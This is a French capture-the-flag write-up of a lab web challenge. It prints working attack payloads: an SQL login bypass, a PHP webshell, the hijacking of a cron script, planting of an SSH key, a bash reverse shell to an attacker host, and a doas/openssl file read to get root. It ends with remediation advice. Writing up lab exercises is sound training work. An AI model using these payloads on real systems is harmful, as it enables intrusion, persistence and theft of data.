# Daemon Slayer 2

- **Catégorie :** Web
- **Difficulté :** Medium (1500 pts)
- **Cible :** `10.10.0.57:445` (Upper — *Infinity Castle*)
- **Objectif :** récupérer le `user.txt` puis le `root.txt`
- **Flags :**
  - User : `EPI{********}`
  - Root : `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Fuzzing de l'application web
  └─> Découverte de la page admin cachée (/upper/admin/?page=demons)
        └─> Injection SQL sur le formulaire de connexion admin  →  bypass auth, accès admin
              └─> Upload d'un fichier PHP malveillant via la fonctionnalité "Demons List"
                    └─> Exécution de commandes (webshell) en tant que www-data
                          └─> Énumération système (users, /var/www, scripts, cron)
                                └─> Découverte du cron "immortality_check.sh" exécuté par muzan
                                      └─> Le dossier /var/www/scripts appartient à www-data → rm + recréation du script possible
                                            └─> Remplacement du script cron par un reverse shell  →  exécution en tant que muzan
                                                  └─> Lecture de /home/muzan/user.txt  →  Flag #1 🏁
                                                        └─> Énumération de privesc (sudo -l, SUID, doas)
                                                              └─> doas.conf : muzan peut lancer "openssl" en root sans mot de passe
                                                                    └─> GTFOBins doas+openssl : lecture arbitraire de fichier en root
                                                                          └─> Lecture de /root/root.txt  →  Flag #2 🏁
```

---

## Techniques utilisées

- Fuzzing de répertoires/fichiers pour découvrir une page d'administration cachée
- Injection SQL (bypass d'authentification sur le panel admin)
- Upload de fichier malveillant (webshell PHP) via une fonctionnalité légitime de l'application
- Exécution de commandes distantes (RCE) via webshell
- Énumération système (utilisateurs, arborescence web, permissions, crontab)
- Élévation de privilèges / pivot latéral via cron mal configuré (dossier writable par un utilisateur différent du propriétaire du fichier exécuté)
- Obtention d'un reverse shell interactif via injection dans un script cron
- Stabilisation de shell (PTY spawn)
- Énumération de vecteurs de privilège (sudo, SUID, `doas`)
- Abus de `doas` mal configuré combiné à un détournement de binaire légitime (GTFOBins — `openssl`)

## Outils utilisés

`ffuf`, `curl`, `bash` (base64), webshell PHP custom, `find`, `ls`, `cat`, `chmod`, `crontab`, `nc` (netcat), `python3` (pty), `nmap`, `ssh-keygen`, `doas`, `openssl`, `dpkg`

---

## 1. Reconnaissance — fuzzing de l'application web

```bash
ffuf -u http://10.10.0.57:445/upper/FUZZ -w <wordlist>
```

```
admin/                  [Status: 200]
```

**Analyse :** le fuzzing a permis de mettre au jour une page d'administration non référencée dans la navigation publique, accessible à l'adresse :

```
http://10.10.0.57:445/upper/admin/?page=demons
```

Le paramètre `page=demons` laisse deviner une structure applicative basée sur l'inclusion de sous-pages.

---

## 2. Injection SQL sur le formulaire d'authentification admin

Le formulaire de connexion du panel admin (`/upper/admin/?page=demons`) ne filtrait/échappait pas correctement les entrées utilisateur envoyées à la requête SQL d'authentification.

```bash
# Payload d'injection SQL classique sur le champ login/mot de passe
' OR 1=1-- -
```

**Technique :** injection SQL de type authentication bypass. En injectant une condition toujours vraie (`OR 1=1`) et en commentant la suite de la requête (`-- -`), la requête `SELECT * FROM users WHERE login='...' AND password='...'` retourne un résultat valide sans connaître le mot de passe réel, ce qui permet de se connecter en tant qu'administrateur.

**Accès obtenu :** authentification réussie sur le panel `admin`, avec accès aux fonctionnalités de gestion (dont la fonctionnalité "Demons List").

---

## 3. Upload d'un webshell via la fonctionnalité "Demons List"

Une fois authentifié en admin, la section "Demons List" du panel permettait d'ajouter des entrées avec upload de fichier — sans validation stricte de l'extension/du type MIME côté serveur.

```bash
# Fichier envoyé via le formulaire d'upload de la Demons List
<?php echo shell_exec($_GET['cmd']); ?>
```

**Explication :** le fichier a été uploadé avec une extension `.php`, exécutable directement par le serveur web une fois déposé dans le dossier d'upload. Le fichier récupéré (`5.php`) a atterri dans :

```
/var/www/upper/upper/uploads/demons/5.php
```

Ce script PHP exécute la commande système passée dans le paramètre GET `cmd`, offrant une exécution de commandes arbitraire (RCE) sur le serveur.

**Accès obtenu :** exécution de commandes en tant que `www-data` via :
```
http://10.10.0.57:445/upper/uploads/demons/5.php?cmd=<commande>
```

---

## 4. Énumération système post-exploitation

```bash
curl "http://10.10.0.57:445/upper/uploads/demons/5.php?cmd=id"
curl "http://10.10.0.57:445/upper/uploads/demons/5.php?cmd=ls%20-la%20/home"
curl "http://10.10.0.57:445/upper/uploads/demons/5.php?cmd=ls%20-la%20/var/www"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)

drwx------ 1 muzan muzan 4096 Aug 27 09:34 muzan

drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 lower
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 scripts
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 upper
```

**Analyse :** le shell obtenu tourne en `www-data`, sans accès direct au home de l'utilisateur cible `muzan` (`drwx------`). L'exploration de `/var/www` révèle un dossier `scripts` contenant un script appartenant à `muzan`, potentiel vecteur de pivot.

---

## 5. Découverte du cron mal configuré

```bash
curl "http://10.10.0.57:445/upper/uploads/demons/5.php?cmd=cat%20/etc/crontab"
curl "http://10.10.0.57:445/upper/uploads/demons/5.php?cmd=ls%20-la%20/var/www/scripts"
curl "http://10.10.0.57:445/upper/uploads/demons/5.php?cmd=ls%20-lad%20/var/www/scripts"
```

```
* * * * * muzan /var/www/scripts/immortality_check.sh

-rwxr-xr-x 1 muzan    muzan     535 Jul 23 13:42 immortality_check.sh

drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 /var/www/scripts
```

**Explication :** le script `immortality_check.sh` est exécuté chaque minute par le cron système, en tant qu'utilisateur `muzan`. Le fichier lui-même appartient à `muzan` (non modifiable directement en écriture par `www-data`), **mais le dossier parent `/var/www/scripts` appartient à `www-data`**. Sous Linux, la permission d'écriture sur un dossier permet de supprimer et recréer les fichiers qu'il contient, indépendamment des permissions du fichier lui-même. Un `rm` suivi d'une recréation du fichier suffit donc à en devenir propriétaire, et donc à en contrôler totalement le contenu — qui sera ensuite exécuté en tant que `muzan` à la prochaine exécution du cron.

---

## 6. Remplacement du script cron et lecture du user.txt

```bash
# Le fichier ne peut pas être écrasé directement (droits du fichier), on le supprime d'abord
curl -G "http://10.10.0.57:445/upper/uploads/demons/5.php" --data-urlencode "cmd=rm /var/www/scripts/immortality_check.sh"

# Script encodé en base64 pour éviter les problèmes de quoting multi-couches (shell -> curl -> PHP -> bash)
echo -e '#!/bin/bash\nfind /home/muzan -maxdepth 2 -type f > /tmp/loot.txt 2>&1' | base64 -w0

curl -G "http://10.10.0.57:445/upper/uploads/demons/5.php" --data-urlencode "cmd=echo <BASE64> | base64 -d > /var/www/scripts/immortality_check.sh"
curl -G "http://10.10.0.57:445/upper/uploads/demons/5.php" --data-urlencode "cmd=chmod +x /var/www/scripts/immortality_check.sh"
```

**Explication :** l'encodage base64 a été nécessaire car un premier essai d'écriture directe du script multi-lignes (avec guillemets imbriqués) a échoué à cause des couches de quoting successives entre le shell local, `curl`, le webshell PHP et bash côté serveur. Encoder la commande en une seule ligne sans caractères spéciaux, puis la décoder côté serveur, contourne ce problème.

Une fois le cron exécuté (délai maximum de 60 secondes) :

```bash
curl "http://10.10.0.57:445/upper/uploads/demons/5.php?cmd=cat%20/tmp/loot.txt"
```

```
/home/muzan/user.txt
```

```bash
cat /home/muzan/user.txt
```

```
EPI{********}
```

🏁 **Flag #1 récupéré.**

---

## 7. Recherche d'un accès interactif en tant que muzan (SSH puis reverse shell)

**Tentative n°1 — clé SSH :** l'idée initiale était d'injecter une clé publique SSH dans `/home/muzan/.ssh/authorized_keys` via le même mécanisme d'exploitation du cron, afin d'obtenir un accès persistant et stable.

```bash
# Génération d'une paire de clés dédiée
ssh-keygen -t rsa -b 4096 -f ~/.ssh/muzan_key -N ""

# Script payload
cat > /tmp/payload.sh << 'EOF'
#!/bin/bash
mkdir -p /home/muzan/.ssh
echo "<clé_publique>" >> /home/muzan/.ssh/authorized_keys
chmod 700 /home/muzan/.ssh
chmod 600 /home/muzan/.ssh/authorized_keys
chown -R muzan:muzan /home/muzan/.ssh
EOF

base64 -w0 /tmp/payload.sh
```

Injection via le webshell (même méthode qu'à l'étape 6) puis tentative de connexion :

```bash
ssh -i ~/.ssh/muzan_key muzan@10.10.0.57
```

```
ssh: connect to host 10.10.0.57 port 22: Connection refused
```

**Analyse :** un scan complet des ports confirme l'absence de service SSH sur la machine.

```bash
nmap -p- --min-rate=1000 10.10.0.57
```

```
PORT    STATE SERVICE
80/tcp  open  http
445/tcp open  microsoft-ds
```

> **Leçon :** ne pas supposer la présence de SSH par habitude — toujours scanner tous les ports avant de bâtir un plan de pivot dessus. Ici, seuls les ports `80` et `445` (HTTP) sont exposés ; le vecteur d'accès interactif doit passer par un reverse shell plutôt que par SSH.

**Tentative n°2 — reverse shell (réussie) :** abandon de la piste SSH, remplacement du script cron par un payload de reverse shell Bash.

```bash
# Écoute côté attaquant
nc -lvnp 4444
```

```bash
# Payload reverse shell
cat > /tmp/rev.sh << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<IP_ATTAQUANT>/4444 0>&1
EOF

base64 -w0 /tmp/rev.sh
```

```bash
curl -G "http://10.10.0.57:445/upper/uploads/demons/5.php" --data-urlencode "cmd=rm /var/www/scripts/immortality_check.sh"
curl -G "http://10.10.0.57:445/upper/uploads/demons/5.php" --data-urlencode "cmd=echo <BASE64> | base64 -d > /var/www/scripts/immortality_check.sh"
curl -G "http://10.10.0.57:445/upper/uploads/demons/5.php" --data-urlencode "cmd=chmod +x /var/www/scripts/immortality_check.sh"
```

Après exécution du cron (jusqu'à 60 secondes d'attente), une connexion arrive sur le listener `nc`, avec un shell en tant que `muzan`.

**Accès obtenu :** shell interactif en tant que `muzan`.

---

## 8. Stabilisation du shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Puis, côté terminal local : `Ctrl+Z` pour suspendre la session, puis :

```bash
stty raw -echo; fg
```

Retour dans le shell (Entrée), puis :

```bash
export TERM=xterm
export SHELL=bash
```

**Explication :** le reverse shell brut (`bash -i >& /dev/tcp/...`) ne dispose pas d'un vrai TTY — pas d'autocomplétion, pas de `Ctrl+C` propre, pas d'édition de ligne. `pty.spawn` alloue un pseudo-terminal complet côté cible, et la manipulation `stty raw -echo` désactive l'echo local pour éviter le double affichage des caractères, rendant le shell utilisable comme un vrai SSH.

```bash
id
whoami
pwd
```

```
uid=1000(muzan) gid=1000(muzan) groups=1000(muzan)
muzan
/home/muzan
```

---

## 9. Énumération de la privesc vers root

```bash
sudo -l
```
→ demande un mot de passe inconnu, piste écartée.

```bash
find / -perm -4000 -type f 2>/dev/null
```

```
/usr/bin/mount
/usr/bin/passwd
/usr/bin/umount
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/chsh
/usr/bin/doas
/usr/bin/sudo
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/sbin/exim4
```

**Analyse :** parmi les binaires SUID standards, deux sortent du lot : `doas` (alternative légère à `sudo`, souvent mal configurée) et `exim4` (MTA avec un historique de CVE de privesc). `doas` est investigué en priorité car sa configuration est généralement lisible sans droits particuliers.

```bash
getcap -r / 2>/dev/null
```
→ aucun résultat, pas de capability exploitable.

```bash
find / -writable -type f 2>/dev/null | grep -v "^/proc" | grep -v "^/sys"
```

```
/home/muzan/.bashrc
/home/muzan/.profile
/home/muzan/.bash_logout
/home/muzan/.ssh/authorized_keys
/var/mail/muzan
/tmp/muzan_watch.log
```

**Analyse :** rien d'exploitable côté fichiers writables (uniquement des fichiers personnels de `muzan`, sans lien avec un processus root).

---

## 10. Découverte de la mauvaise configuration `doas`

```bash
cat /etc/doas.conf
```

```
permit nopass muzan as root cmd openssl
```

**Explication :** `doas.conf` autorise `muzan` à exécuter **le binaire `openssl` en tant que `root`, sans mot de passe** (`nopass`). Or `openssl` fait partie des binaires référencés dans [GTFOBins](https://gtfobins.github.io/gtfobins/openssl/) comme détournable pour lire ou écrire des fichiers arbitraires avec les privilèges du binaire — ici root — via la sous-commande `enc`, sans nécessiter de compilateur ni de moteur externe.

> **Fausse piste explorée :** une première tentative visait à compiler un moteur OpenSSL malveillant (`.so` chargé dynamiquement via un `openssl.cnf` custom) pour obtenir un shell root complet. Cette technique a échoué car **`gcc` n'était pas installé** sur la cible (`bash: gcc: command not found`). Faute de compilateur disponible, la technique de lecture directe de fichier via `openssl enc` a été utilisée à la place — plus simple et suffisante pour lire le flag.

---

## 11. Exploitation — lecture de root.txt via `doas openssl enc`

```bash
doas openssl enc -in /root/root.txt
```

**Explication :** la sous-commande `openssl enc` sert normalement à chiffrer/déchiffrer un flux. Sans algorithme de chiffrement spécifié, elle se contente de lire le fichier passé en `-in` et de le reproduire sur la sortie standard (comportement équivalent à un `cat`). Comme la commande est exécutée via `doas` avec les privilèges root (`nopass`), openssl peut lire `/root/root.txt` bien que `muzan` n'y ait normalement pas accès — le fichier est alors simplement affiché dans le terminal.

```
EPI{********}
```

🏁 **Flag #2 récupéré — Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Panel admin découvrable par fuzzing** : ne pas se reposer sur l'obscurité (security through obscurity), et mettre en place une authentification forte + restriction d'accès par IP/VPN pour toute interface d'administration.
- **Injection SQL sur le formulaire d'authentification** : utiliser systématiquement des requêtes préparées (prepared statements / PDO avec paramètres liés) au lieu de concaténer les entrées utilisateur dans les requêtes SQL.
- **Upload de fichier sans validation** : whitelister strictement les extensions et types MIME autorisés, renommer les fichiers uploadés, les stocker hors de la webroot exécutable, et désactiver l'exécution de scripts dans le dossier d'upload (ex. via configuration serveur).
- **Cron exécuté par un utilisateur avec un dossier de script writable par un autre utilisateur** : s'assurer que les dossiers contenant des scripts exécutés par cron appartiennent au même utilisateur (ou à root) que le script lui-même, avec des permissions restrictives (`root:root`, `750` par exemple), pour empêcher tout remplacement par un utilisateur moins privilégié.
- **Principe du moindre privilège (www-data)** : le compte `www-data` ne devrait avoir aucun droit d'écriture sur des ressources destinées à être exécutées par d'autres utilisateurs du système.
- **Configuration `doas`/`sudo` trop permissive** : ne jamais autoriser `nopass` sur un binaire générique capable de lire/écrire des fichiers arbitraires ou d'exécuter du code (`openssl`, `find`, `vim`, etc. — voir GTFOBins). Restreindre aux seuls arguments strictement nécessaires (ex. wrapper dédié) plutôt qu'au binaire complet.
- **Principe du moindre privilège (muzan)** : un compte utilisateur standard ne devrait avoir besoin d'aucun accès root, même partiel, sauf besoin métier explicite et documenté.